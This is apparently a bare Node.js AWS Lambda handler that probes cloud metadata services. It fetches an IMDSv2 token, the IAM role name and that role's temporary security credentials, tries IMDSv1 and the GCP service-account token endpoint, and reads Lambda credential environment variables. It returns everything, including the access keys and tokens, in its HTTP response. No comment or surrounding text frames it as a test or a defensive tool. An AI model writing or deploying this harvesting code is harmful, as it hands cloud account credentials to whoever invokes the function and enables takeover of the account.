const http = require('http');

function httpGet(url, headers = {}) {
  return new Promise((resolve) => {
    const opts = { headers, timeout: 4000 };
    http.get(url, opts, (res) => {
      let data = '';
      res.on('data', d => data += d);
      res.on('end', () => resolve({ status: res.statusCode, body: data }));
    }).on('error', (e) => resolve({ status: 0, body: e.message }))
      .on('timeout', () => resolve({ status: 0, body: 'TIMEOUT' }));
  });
}

exports.handler = async () => {
  const results = {};

  // IMDSv2 token
  const tokenRes = await new Promise((resolve) => {
    const req = http.request({
      hostname: '169.254.169.254',
      path: '/latest/api/token',
      method: 'PUT',
      headers: { 'X-aws-ec2-metadata-token-ttl-seconds': '21600' },
      timeout: 4000
    }, (res) => {
      let data = '';
      res.on('data', d => data += d);
      res.on('end', () => resolve({ status: res.statusCode, body: data }));
    });
    req.on('error', e => resolve({ status: 0, body: e.message }));
    req.on('timeout', () => resolve({ status: 0, body: 'TIMEOUT' }));
    req.end();
  });

  results.imdsv2_token = tokenRes;

  if (tokenRes.status === 200 && tokenRes.body.length > 10) {
    const token = tokenRes.body.trim();
    const roleRes = await httpGet(
      'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
      { 'X-aws-ec2-metadata-token': token }
    );
    results.iam_role = roleRes;

    if (roleRes.status === 200 && roleRes.body.length > 2) {
      const roleName = roleRes.body.trim();
      const credsRes = await httpGet(
        `http://169.254.169.254/latest/meta-data/iam/security-credentials/${roleName}`,
        { 'X-aws-ec2-metadata-token': token }
      );
      results.iam_credentials = credsRes;
    }
  }

  // IMDSv1 fallback
  results.imdsv1 = await httpGet('http://169.254.169.254/latest/meta-data/');

  // GCP metadata
  results.gcp_metadata = await httpGet(
    'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token',
    { 'Metadata-Flavor': 'Google' }
  );

  // Lambda env vars
  results.env = {
    AWS_REGION: process.env.AWS_REGION,
    AWS_LAMBDA_FUNCTION_NAME: process.env.AWS_LAMBDA_FUNCTION_NAME,
    AWS_EXECUTION_ENV: process.env.AWS_EXECUTION_ENV,
    AWS_SESSION_TOKEN: process.env.AWS_SESSION_TOKEN ? 'PRESENT' : 'ABSENT',
    AWS_SECRET_ACCESS_KEY: process.env.AWS_SECRET_ACCESS_KEY ? 'PRESENT' : 'ABSENT',
    AWS_ACCESS_KEY_ID: process.env.AWS_ACCESS_KEY_ID || 'ABSENT',
    LAMBDA_TASK_ROOT: process.env.LAMBDA_TASK_ROOT,
    LAMBDA_RUNTIME_DIR: process.env.LAMBDA_RUNTIME_DIR,
  };

  return {
    statusCode: 200,
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(results, null, 2)
  };
};
